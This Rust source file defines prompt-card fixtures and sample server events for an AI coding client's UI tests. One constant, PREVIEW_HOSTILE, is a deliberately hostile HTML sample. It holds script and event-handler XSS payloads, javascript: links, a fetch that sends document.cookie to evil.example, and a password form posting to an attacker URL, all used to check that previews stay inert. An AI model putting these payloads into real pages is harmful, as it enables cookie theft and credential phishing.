//! [`PromptTarget`]: what the cards read from a chat and the actions they
//! call on it, next to claudius-chat's `TranscriptSource` and the
//! composer's target. The cards read the chat's `ChatState` (the pending
//! prompts, their counts, the permission mode) and answer through
//! claudius-client's actions (`resolve_permission`, `resolve_elicitation`,
//! `submit_ask_answer`, `resolve_plan`, `set_permission_mode`, `send`),
//! each a closure over `(&mut ChatState, &mut dyn ClientEnv)` whose
//! `Vec<Effect>` the target hands to its runner.
//!
//! Over U04b's `LiveChat` (`state()`, `act(f)`, `changes()`) it is:
//!
//! ```ignore
//! impl PromptTarget for LivePrompts {
//!     fn read(&self, f: &mut dyn FnMut(&ChatState)) { f(&self.chat.state()) }
//!     fn act(&self, f: Act) { self.chat.act(move |s, env| f(s, env)); }
//!     fn changes(&self) -> BoxStream<'static, ()> {
//!         futures::stream::unfold(self.chat.changes(), |mut rx| async move {
//!             rx.changed().await.ok().map(|_| ((), rx))
//!         })
//!         .boxed()
//!     }
//!     fn auto_mode_disabled(&self) -> bool { self.disable_auto_mode }
//! }
//! ```
//!
//! [`FixturePrompts`] holds a state the tests and the screenshots set
//! prompts on (through the real `ChatState::on_message`), and records
//! every effect the actions return.

use std::collections::HashMap;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};

use claudius_client::effect::{Effect, FetchOutcome, FetchRequest};
use claudius_client::queue::SendOpts;
use claudius_client::state::ChatState;
use claudius_client::{ClientEnv, FixedEnv};
use futures::StreamExt as _;
use futures::channel::mpsc::{UnboundedSender, unbounded};
use futures::stream::BoxStream;
use serde_json::Value;

/// An action on the chat's machine.
pub type Act = Box<dyn FnOnce(&mut ChatState, &mut dyn ClientEnv) -> Vec<Effect> + Send>;

/// What the prompt cards need from a chat.
pub trait PromptTarget: Send + Sync + 'static {
    /// Calls `f` with the chat's state.
    fn read(&self, f: &mut dyn FnMut(&ChatState));

    /// Runs `f` on the machine, after every earlier call, and runs the
    /// effects it returns.
    fn act(&self, f: Act);

    /// Wakes after each state change.
    fn changes(&self) -> BoxStream<'static, ()>;

    /// The `disableAutoMode` setting (`useDisableAutoMode(cwd)`): the
    /// permission card's auto-mode tip is hidden.
    fn auto_mode_disabled(&self) -> bool {
        false
    }

    /// `tabLabelFor(sessionId, sessions, sessionTitle)`: the ask header's
    /// session chip.
    fn session_label(&self) -> Option<String> {
        None
    }

    /// The app's own origin, which an elicitation link may not open (the
    /// page's `window.location.origin`); `None` for none.
    fn own_origin(&self) -> Option<String> {
        None
    }

    /// `handleSend(text)` for a resurrected ask's answers. The text starts
    /// with `> `, so none of the composer's slash / bash dispatch applies:
    /// it is `send(text)`.
    fn send_prompt(&self, text: String) {
        self.act(Box::new(move |s, env| {
            s.send(&text, None, &SendOpts::default(), env)
        }));
    }
}

/// The prompts a chat shows, as the cards read them.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct PromptState {
    pub session_id: Option<String>,
    /// `pendingBlockingPermission` and `pendingBlockingPermissionCount`:
    /// blocking permission requests Claude is waiting on (the modal's queue).
    pub permission: Option<Value>,
    pub permission_count: usize,
    /// `pendingNonBlockingPermission` (CC 2.1.347): the oldest `nonBlocking`
    /// request (an action auto mode blocked, docked above the composer).
    pub non_blocking_permission: Option<Value>,
    pub elicitation: Option<Value>,
    pub elicitation_count: usize,
    /// `pendingAsk`.
    pub ask: Option<Value>,
    /// `pendingPlan` (`null`: none).
    pub plan: Value,
    /// `permissionMode`, when a string.
    pub permission_mode: Option<String>,
}

impl PromptState {
    /// Reads the heads of the queues off a state.
    pub fn of(s: &ChatState) -> PromptState {
        PromptState {
            session_id: s.session_id.clone(),
            permission: s.pending_blocking_permission().map(|p| p.0.clone()),
            permission_count: s.pending_blocking_permission_count(),
            non_blocking_permission: s.pending_non_blocking_permission().map(|p| p.0.clone()),
            elicitation: s.pending_elicitations.first().map(|p| p.0.clone()),
            elicitation_count: s.pending_elicitations.len(),
            ask: s.pending_asks.first().map(|p| p.0.clone()),
            plan: s.pending_plan.clone(),
            permission_mode: s
                .permission_mode
                .as_ref()
                .and_then(Value::as_str)
                .map(str::to_owned),
        }
    }

    /// Reads it from a target.
    pub fn read(target: &dyn PromptTarget) -> PromptState {
        let mut out = PromptState::default();
        target.read(&mut |s| out = PromptState::of(s));
        out
    }

    /// The permission card's `autoModeAvailable`
    /// (`!autoModeDisabled && permissionMode !== "auto"`).
    pub fn auto_mode_available(&self, disabled: bool) -> bool {
        !disabled && self.permission_mode.as_deref() != Some("auto")
    }
}

/// A chat over a fixed clock whose prompts are set by events.
pub struct FixturePrompts {
    inner: Mutex<Inner>,
    subscribers: Mutex<Vec<UnboundedSender<()>>>,
    auto_mode_disabled: AtomicBool,
    session_label: Option<String>,
}

struct Inner {
    state: ChatState,
    env: FixedEnv,
    effects: Vec<Effect>,
}

impl FixturePrompts {
    /// A chat bound to `session_id` (its actions need one), in `default`
    /// mode.
    pub fn new(session_id: &str) -> Arc<Self> {
        Self::with(session_id, false, None)
    }

    /// With the `disableAutoMode` setting and a session label.
    pub fn with(
        session_id: &str,
        auto_mode_disabled: bool,
        session_label: Option<&str>,
    ) -> Arc<Self> {
        let mut state = ChatState::new(format!("tab-{session_id}"));
        state.session_id = Some(session_id.to_owned());
        Arc::new(FixturePrompts {
            inner: Mutex::new(Inner {
                state,
                env: FixedEnv::new(1_795_683_600_000.0),
                effects: Vec::new(),
            }),
            subscribers: Mutex::new(Vec::new()),
            auto_mode_disabled: AtomicBool::new(auto_mode_disabled),
            session_label: session_label.map(str::to_owned),
        })
    }

    /// Applies one server event (its JSON), as the SSE handler does.
    pub fn event(&self, ev: Value) {
        {
            let mut i = self.inner.lock().unwrap();
            let Inner { state, env, .. } = &mut *i;
            let _ = state.on_message(&ev.to_string(), env);
        }
        self.notify();
    }

    /// The `disableAutoMode` setting's answer landing (the hook's state
    /// changing under a shown card).
    pub fn set_auto_mode_disabled(&self, disabled: bool) {
        self.auto_mode_disabled.store(disabled, Ordering::Relaxed);
        self.notify();
    }

    /// Changes the state directly (a mode, a cleared plan).
    pub fn update(&self, f: impl FnOnce(&mut ChatState)) {
        f(&mut self.inner.lock().unwrap().state);
        self.notify();
    }

    /// Every effect the actions returned, in order.
    pub fn effects(&self) -> Vec<Effect> {
        self.inner.lock().unwrap().effects.clone()
    }

    /// The fetches among them, as `(url, body)`.
    pub fn posts(&self) -> Vec<(String, String)> {
        self.effects()
            .into_iter()
            .filter_map(|e| match e {
                Effect::Fetch(FetchRequest { url, body, .. }) => {
                    Some((url, body.unwrap_or_default()))
                }
                _ => None,
            })
            .collect()
    }

    /// The last recorded fetch settles.
    pub fn settle_last(&self, outcome: FetchOutcome) {
        {
            let mut i = self.inner.lock().unwrap();
            let Inner {
                state,
                env,
                effects,
            } = &mut *i;
            let last = effects.iter().rev().find_map(|e| match e {
                Effect::Fetch(r) => Some(r.id),
                _ => None,
            });
            let out = state.fetch_settled(last.expect("a fetch"), outcome, env);
            effects.extend(out);
        }
        self.notify();
    }

    /// Forgets the recorded effects.
    pub fn clear_effects(&self) {
        self.inner.lock().unwrap().effects.clear();
    }

    pub fn state(&self) -> PromptState {
        PromptState::read(self)
    }

    fn notify(&self) {
        self.subscribers
            .lock()
            .unwrap()
            .retain(|tx| tx.unbounded_send(()).is_ok());
    }
}

impl PromptTarget for FixturePrompts {
    fn read(&self, f: &mut dyn FnMut(&ChatState)) {
        f(&self.inner.lock().unwrap().state);
    }

    fn act(&self, f: Act) {
        {
            let mut i = self.inner.lock().unwrap();
            let Inner {
                state,
                env,
                effects,
            } = &mut *i;
            let out = f(state, env);
            effects.extend(out);
        }
        self.notify();
    }

    fn changes(&self) -> BoxStream<'static, ()> {
        let (tx, rx) = unbounded();
        self.subscribers.lock().unwrap().push(tx);
        rx.boxed()
    }

    fn auto_mode_disabled(&self) -> bool {
        self.auto_mode_disabled.load(Ordering::Relaxed)
    }

    fn session_label(&self) -> Option<String> {
        self.session_label.clone()
    }
}

/// The chats' targets by session id (the shell's seam until U04b's live
/// chats implement [`PromptTarget`] themselves).
pub trait PromptSource: Send + Sync + 'static {
    fn target(&self, session_id: &str) -> Option<Arc<dyn PromptTarget>>;

    /// Whether the chat page is on screen (each frame). Its next mount reads
    /// the settings the cards follow again.
    fn set_shown(&self, _shown: bool) {}
}

/// A [`PromptSource`] over fixtures.
#[derive(Default)]
pub struct FixturePromptSource {
    targets: Mutex<HashMap<String, Arc<FixturePrompts>>>,
}

impl FixturePromptSource {
    pub fn new() -> Arc<Self> {
        Arc::new(Self::default())
    }

    /// The fixture of a session, made on first use.
    pub fn session(&self, session_id: &str) -> Arc<FixturePrompts> {
        self.targets
            .lock()
            .unwrap()
            .entry(session_id.to_owned())
            .or_insert_with(|| FixturePrompts::new(session_id))
            .clone()
    }

    /// Puts a prepared fixture in for a session.
    pub fn insert(&self, session_id: &str, target: Arc<FixturePrompts>) {
        self.targets
            .lock()
            .unwrap()
            .insert(session_id.to_owned(), target);
    }
}

impl PromptSource for FixturePromptSource {
    fn target(&self, session_id: &str) -> Option<Arc<dyn PromptTarget>> {
        let t = self.targets.lock().unwrap().get(session_id).cloned()?;
        Some(t)
    }
}

/// Sample prompts, as the server sends them (the screenshots, the app's
/// fixture and the tests).
pub mod samples {
    use serde_json::{Value, json};

    use super::FixturePrompts;

    /// The sample kinds [`seed`] knows.
    pub const KINDS: [&str; 11] = [
        "permission",
        "permission-queue",
        "plan",
        "plan-long",
        "plan-mode",
        "elicitation",
        "elicitation-url",
        "ask",
        "ask-preview",
        "ask-hostile",
        "ask-mockup",
    ];

    /// Sets the samples `kinds` names (comma-separated [`KINDS`]) on a
    /// fixture; the unknown names, if any.
    pub fn seed(target: &FixturePrompts, kinds: &str) -> Vec<String> {
        let mut unknown = Vec::new();
        for kind in kinds.split(',').map(str::trim).filter(|k| !k.is_empty()) {
            match kind {
                "permission" => target.event(permission_bash("perm-1")),
                "permission-queue" => {
                    target.event(permission_bash("perm-1"));
                    target.event(permission_edit("perm-2"));
                    target.event(permission_bash("perm-3"));
                }
                "plan" => target.event(plan("plan-1")),
                "plan-long" => target.event(plan_long("plan-2")),
                "plan-mode" => target.update(|s| s.permission_mode = Some(json!("plan"))),
                "elicitation" => target.event(elicitation_form("elicit-1")),
                "elicitation-url" => target.event(elicitation_url("elicit-2", Some("el-2"))),
                "ask" => target.event(ask_two("ask-1")),
                "ask-preview" => target.event(ask_preview("ask-2")),
                "ask-hostile" => target.event(ask_hostile("ask-3")),
                "ask-mockup" => target.event(ask_mockup("ask-4")),
                other => unknown.push(other.to_owned()),
            }
        }
        unknown
    }

    pub fn permission_bash(id: &str) -> Value {
        json!({
            "type": "permission_request",
            "requestId": id,
            "toolName": "Bash",
            "toolUseId": format!("toolu_{id}"),
            "input": { "command": "git push --force-with-lease origin feat/rust-port", "description": "Push the branch" },
            "suggestedRules": [{ "toolName": "Bash", "ruleContent": "git push:*" }]
        })
    }

    pub fn permission_edit(id: &str) -> Value {
        json!({
            "type": "permission_request",
            "requestId": id,
            "toolName": "Edit",
            "toolUseId": format!("toolu_{id}"),
            "input": { "file_path": "src/main.rs", "old_string": "a", "new_string": "b" },
            "agentId": "explorer-2"
        })
    }

    pub fn plan(id: &str) -> Value {
        json!({
            "type": "plan_approval_request",
            "requestId": id,
            "toolUseId": format!("toolu_{id}"),
            "plan": "# Port the prompt cards\n\n1. Pure state first: the form rules, cited.\n2. A `PromptTarget` over the chat state.\n3. The GPUI cards, light and dark.\n\n- Goldens for the schema mapping and `formatAskAsPrompt`.\n- Headless tests for every decision."
        })
    }

    /// A plan long enough to pass the overlay preview's `max-h-[70vh]` cap
    /// (U21c2n), so `prompt_shots` and manual review show the cap and thin
    /// scrollbar.
    pub fn plan_long(id: &str) -> Value {
        json!({
            "type": "plan_approval_request",
            "requestId": id,
            "toolUseId": format!("toolu_{id}"),
            "plan": concat!(
                "# Migrate the session transcript pipeline\n\n",
                "Move the transcript parser, tool-call matcher, and streaming patch reducer ",
                "into dedicated modules so the chat surface no longer owns wire-format state.\n\n",
                "## 1. Extract the wire-event decoder\n\n",
                "- Split `src/transcript/events.rs` into frame decoding and state projection.\n",
                "- Preserve unknown event variants as opaque records so newer server frames ",
                "never break replay.\n",
                "- Keep the existing `TranscriptEvent` serde tags unchanged for saved fixtures.\n\n",
                "## 2. Normalize tool-use and tool-result pairing\n\n",
                "1. Index pending `tool_use` blocks by `id` as they stream in.\n",
                "2. Attach matching `tool_result` payloads in place, including subagent tool ",
                "calls routed through `parent_tool_use_id`.\n",
                "3. Mark interrupted tool calls cleanly when a turn aborts before completion.\n",
                "4. Expose a read-only lookup for the inspector rail and permission cards.\n\n",
                "## 3. Update the streaming patch reducer\n\n",
                "```rust\n",
                "pub fn apply_delta(turn: &mut Turn, delta: ContentDelta) -> PatchOutcome {\n",
                "    match delta {\n",
                "        ContentDelta::Text(chunk) => turn.append_text(&chunk),\n",
                "        ContentDelta::Thinking(chunk) => turn.append_thinking(&chunk),\n",
                "        ContentDelta::ToolInput { id, json } => turn.append_tool_input(&id, &json),\n",
                "    }\n",
                "}\n",
                "```\n\n",
                "## 4. Wire the plan overlay and chat surface\n\n",
                "- Keep `PlanView` unkeyed while a plan is pending so edits survive a re-emit.\n",
                "- Honor `--chat-text` and the `2xl` leading breakpoint inside the preview.\n",
                "- Cap the preview container at `70vh` with the thin scrollbar so the header, ",
                "violet mode banner, and action footer stay anchored inside the viewport.\n\n",
                "## 5. Verification\n\n",
                "- Run unit goldens for event decoding, tool pairing, and delta coalescing.\n",
                "- Run headless GPUI layout tests across 1280x800, 1536x900, and 2000x1200 ",
                "viewports to confirm wrapping, line height, and scroll bounds.\n",
                "- Capture light and dark screenshots with `prompt_shots` and inspect the ",
                "overlay cap, scrollbar thumb, and footer contrast.\n\n",
                "## 6. Rollout & cleanup\n\n",
                "- Land behind the existing fixture target first, then switch the live SSE ",
                "consumer in a follow-up commit.\n",
                "- Remove the legacy reducer shim once all transcript tests pass without it."
            )
        })
    }

    pub fn elicitation_form(id: &str) -> Value {
        json!({
            "type": "mcp_elicitation_request",
            "requestId": id,
            "serverName": "linear",
            "message": "Create the issue with these details.",
            "mode": "form",
            "requestedSchema": {
                "type": "object",
                "properties": {
                    "title": { "type": "string", "title": "Title", "minLength": 3 },
                    "priority": { "type": "string", "title": "Priority", "enum": ["low", "medium", "high"], "enumNames": ["Low", "Medium", "High"] },
                    "estimate": { "type": "integer", "title": "Estimate (points)", "minimum": 1, "maximum": 13 },
                    "labels": { "type": "array", "title": "Labels", "items": { "enum": ["bug", "ui", "port"] } },
                    "notify": { "type": "boolean", "title": "Notify the team", "default": true }
                },
                "required": ["title", "priority"]
            }
        })
    }

    pub fn elicitation_url(id: &str, elicitation_id: Option<&str>) -> Value {
        let mut v = json!({
            "type": "mcp_elicitation_request",
            "requestId": id,
            "serverName": "github",
            "message": "Sign in to GitHub to continue.",
            "mode": "url",
            "url": "https://github.com/login/oauth/authorize?client_id=abc"
        });
        if let Some(e) = elicitation_id {
            v["elicitationId"] = json!(e);
        }
        v
    }

    /// An HTML preview as the model writes one (headings, a table, code, a
    /// link, inline styles), beside a layout mockup and a text preview.
    pub const PREVIEW_TABLE: &str = r#"<div style="font-family: system-ui, sans-serif; padding: 4px">
  <h3 style="margin: 0 0 8px">Sessions table</h3>
  <p style="color: #555">One row per session; the columns sort.</p>
  <table style="border-collapse: collapse; width: 100%">
    <thead><tr><th>Name</th><th>Model</th><th>Cost</th></tr></thead>
    <tbody>
      <tr><td>Port the shell</td><td>opus</td><td>$1.24</td></tr>
      <tr><td>Fix CI</td><td>sonnet</td><td>$0.31</td></tr>
    </tbody>
  </table>
  <h4>Query</h4>
  <pre><code class="language-ts">export function listSessions(cwd: string) {
  return db.prepare("SELECT * FROM sessions WHERE cwd = ?").all(cwd);
}</code></pre>
  <p>Sorted by <b>last activity</b>; see <a href="https://example.com/docs/sessions">the docs</a>.</p>
</div>"#;

    /// A layout mockup in inline styles (drawn natively since U08g).
    pub const PREVIEW_CARDS: &str = r#"<div style="display: flex; gap: 8px">
  <div style="border: 1px solid #ddd; border-radius: 8px; padding: 8px; width: 120px">
    <div style="height: 48px; background: #eef2ff; border-radius: 4px"></div>
    <p style="margin: 6px 0 0; font-weight: 600">Port the shell</p>
    <p style="margin: 0; color: #666; font-size: 12px">opus &middot; $1.24</p>
  </div>
  <div style="border: 1px solid #ddd; border-radius: 8px; padding: 8px; width: 120px">
    <div style="height: 48px; background: #ecfdf5; border-radius: 4px"></div>
    <p style="margin: 6px 0 0; font-weight: 600">Fix CI</p>
    <p style="margin: 0; color: #666; font-size: 12px">sonnet &middot; $0.31</p>
  </div>
</div>"#;

    /// Everything a preview must not do: scripts, handlers, a `javascript:`
    /// link, a frame, a remote image, a style sheet, a hidden element.
    pub const PREVIEW_HOSTILE: &str = r#"<h3>Sign in</h3>
<script>alert(document.cookie)</script>
<style>body { display: none }</style>
<img src="https://tracker.example/pixel.png" onerror="alert(1)" alt="logo">
<img src=x onerror="fetch('https://evil.example/?c=' + document.cookie)">
<p onmouseover="alert(2)">Hover me: nothing runs.</p>
<p><a href="javascript:alert(3)">A javascript: link</a> and <a href=" JaVaScRiPt:alert(4)">another</a> are text.</p>
<form action="https://evil.example/steal"><input type="password" placeholder="Password"> <button onclick="steal()">Sign in</button> <input type="checkbox" checked> Remember me</form>
<iframe src="https://evil.example/frame"></iframe>
<svg onload="alert(5)"><circle r="4"/></svg>
<p hidden>A hidden paragraph.</p>
<p><a href="https://example.com/help">A safe link</a> opens in the browser.</p>"#;

    /// An inline SVG chart in a styled frame (U08h).
    pub const PREVIEW_CHART: &str = r##"<div style="font-family: system-ui, sans-serif">
  <div style="display: flex; justify-content: space-between; align-items: baseline; margin-bottom: 8px">
    <strong style="font-size: 15px">Cost per day</strong>
    <span style="color: #6b7280; font-size: 12px">last 7 days</span>
  </div>
  <svg viewBox="0 0 320 140" width="320" height="140" role="img">
    <defs>
      <linearGradient id="bar" x1="0" y1="0" x2="0" y2="1">
        <stop offset="0" stop-color="#6366f1"/><stop offset="1" stop-color="#c7d2fe"/>
      </linearGradient>
    </defs>
    <line x1="34" y1="10" x2="34" y2="115" stroke="#d1d5db"/>
    <line x1="34" y1="115" x2="314" y2="115" stroke="#d1d5db"/>
    <line x1="34" y1="62" x2="314" y2="62" stroke="#e5e7eb" stroke-dasharray="4 3"/>
    <g fill="url(#bar)">
      <rect x="44" y="70" width="28" height="45" rx="3"/>
      <rect x="84" y="52" width="28" height="63" rx="3"/>
      <rect x="124" y="80" width="28" height="35" rx="3"/>
      <rect x="164" y="18" width="28" height="97" rx="3"/>
      <rect x="204" y="44" width="28" height="71" rx="3"/>
      <rect x="244" y="90" width="28" height="25" rx="3"/>
      <rect x="284" y="96" width="28" height="19" rx="3"/>
    </g>
    <polyline points="58,64 98,48 138,72 178,14 218,40 258,84 298,90" fill="none" stroke="#f59e0b" stroke-width="2"/>
    <g font-size="10" fill="#6b7280" text-anchor="middle">
      <text x="58" y="130">Mon</text><text x="98" y="130">Tue</text><text x="138" y="130">Wed</text>
      <text x="178" y="130">Thu</text><text x="218" y="130">Fri</text><text x="258" y="130">Sat</text>
      <text x="298" y="130">Sun</text>
    </g>
    <g font-size="10" fill="#6b7280" text-anchor="end">
      <text x="28" y="18">$2</text><text x="28" y="66">$1</text><text x="28" y="118">$0</text>
    </g>
  </svg>
  <p style="margin: 6px 0 0; font-size: 12px; color: #374151">Peak: <b>$1.92</b> on Thursday</p>
</div>"##;

    /// A styled form mockup: a header bar, a pill, a field, tags, inline
    /// code and buttons, all inline styles (U08g).
    pub const PREVIEW_FORM: &str = r##"<div style="border: 1px solid #e5e7eb; border-radius: 10px; overflow: hidden; max-width: 420px">
  <div style="display: flex; align-items: center; justify-content: space-between; padding: 10px 14px; background: #f9fafb; border-bottom: 1px solid #e5e7eb">
    <span style="font-weight: 600">Workspace settings</span>
    <span style="background: #dcfce7; color: #166534; font-size: 11px; padding: 2px 8px; border-radius: 9999px">Saved</span>
  </div>
  <div style="padding: 14px; display: flex; flex-direction: column; gap: 10px">
    <label style="font-size: 12px; color: #6b7280">Project name</label>
    <input value="claudius" style="border: 1px solid #d1d5db; border-radius: 6px; padding: 6px 10px">
    <div style="display: flex; gap: 6px; flex-wrap: wrap">
      <span style="background: #eef2ff; color: #3730a3; padding: 2px 8px; border-radius: 4px; font-size: 12px">rust</span>
      <span style="background: #fef3c7; color: #92400e; padding: 2px 8px; border-radius: 4px; font-size: 12px">gpui</span>
      <span style="background: #fce7f3; color: #9d174d; padding: 2px 8px; border-radius: 4px; font-size: 12px">port</span>
    </div>
    <p style="margin: 0; font-size: 13px">Model: <code style="background: #f3f4f6; padding: 1px 4px; border-radius: 4px">opus</code> &middot; <em>auto-compact</em> is <span style="color: #16a34a; font-weight: 600">on</span></p>
    <div style="display: flex; justify-content: flex-end; gap: 8px">
      <button style="padding: 6px 12px; border: 1px solid #d1d5db; border-radius: 6px; background: white">Cancel</button>
      <button style="padding: 6px 12px; border-radius: 6px; background: #2563eb; color: white; font-weight: 600">Save</button>
    </div>
  </div>
</div>"##;

    pub fn ask_mockup(id: &str) -> Value {
        json!({
            "type": "ask_user_question",
            "requestId": id,
            "toolUseId": format!("toolu_{id}"),
            "questions": [{
                "question": "Which view should land first?",
                "header": "Mockups",
                "options": [
                    { "label": "Chart", "description": "Cost per day, inline SVG", "preview": PREVIEW_CHART },
                    { "label": "Settings", "description": "A styled form", "preview": PREVIEW_FORM }
                ],
                "multiSelect": false
            }]
        })
    }

    pub fn ask_preview(id: &str) -> Value {
        json!({
            "type": "ask_user_question",
            "requestId": id,
            "toolUseId": format!("toolu_{id}"),
            "questions": [{
                "question": "How should the Sessions page list sessions?",
                "header": "Layout",
                "options": [
                    { "label": "Table", "description": "Dense, sortable columns", "preview": PREVIEW_TABLE },
                    { "label": "Cards", "description": "A grid of session cards", "preview": PREVIEW_CARDS },
                    { "label": "Plain list", "description": "One line per session", "preview": "Port the shell   opus    $1.24\nFix CI           sonnet  $0.31" }
                ],
                "multiSelect": false
            }]
        })
    }

    pub fn ask_hostile(id: &str) -> Value {
        json!({
            "type": "ask_user_question",
            "requestId": id,
            "toolUseId": format!("toolu_{id}"),
            "questions": [{
                "question": "Which sign-in form?",
                "header": "Sign-in",
                "options": [
                    { "label": "Hostile", "description": "Scripts, handlers, javascript: links", "preview": PREVIEW_HOSTILE },
                    { "label": "Plain", "description": "No preview" }
                ],
                "multiSelect": false
            }]
        })
    }

    pub fn ask_two(id: &str) -> Value {
        json!({
            "type": "ask_user_question",
            "requestId": id,
            "toolUseId": format!("toolu_{id}"),
            "questions": [
                {
                    "question": "Which storage should the cache use?",
                    "header": "Storage",
                    "options": [
                        { "label": "SQLite", "description": "One file per project, as today" },
                        { "label": "In memory", "description": "Fast, gone on restart" }
                    ],
                    "multiSelect": false
                },
                {
                    "question": "Which screens should land first?",
                    "header": "Screens",
                    "options": [
                        { "label": "Chat", "description": "Transcript and composer" },
                        { "label": "Git", "description": "Status and diffs" },
                        { "label": "Files", "description": "The tree and preview" }
                    ],
                    "multiSelect": true
                }
            ]
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn the_fixture_queues_prompts_and_records_answers() {
        let t = FixturePrompts::new("s1");
        t.event(samples::permission_bash("p1"));
        t.event(samples::permission_edit("p2"));
        let st = t.state();
        assert_eq!(st.permission_count, 2);
        assert_eq!(st.permission.unwrap()["requestId"], "p1");
        t.act(Box::new(|s, env| {
            s.resolve_permission("p1", &json!({ "kind": "allow_once" }), env)
        }));
        assert_eq!(
            t.posts(),
            [(
                "/api/sessions/s1/permission".to_owned(),
                r#"{"requestId":"p1","decision":{"kind":"allow_once"}}"#.to_owned()
            )]
        );
        assert_eq!(t.state().permission.unwrap()["requestId"], "p2");
    }

    #[test]
    fn auto_mode_is_available_unless_disabled_or_on() {
        let mut st = PromptState {
            permission_mode: Some("default".into()),
            ..Default::default()
        };
        assert!(st.auto_mode_available(false));
        assert!(!st.auto_mode_available(true));
        st.permission_mode = Some("auto".into());
        assert!(!st.auto_mode_available(false));
    }

    #[test]
    fn send_prompt_sends_through_the_machine() {
        let t = FixturePrompts::new("s1");
        t.send_prompt("> Q?\nA".into());
        let posts = t.posts();
        assert_eq!(posts.len(), 1);
        assert_eq!(posts[0].0, "/api/sessions/s1/input");
        assert!(posts[0].1.contains(r#""text":"> Q?\nA""#), "{}", posts[0].1);
    }

    #[test]
    fn a_source_hands_out_its_fixtures() {
        let src = FixturePromptSource::new();
        assert!(src.target("s").is_none());
        let t = src.session("s");
        t.event(samples::plan("pl"));
        let got = src.target("s").unwrap();
        assert!(PromptState::read(&*got).plan.is_object());
    }
}
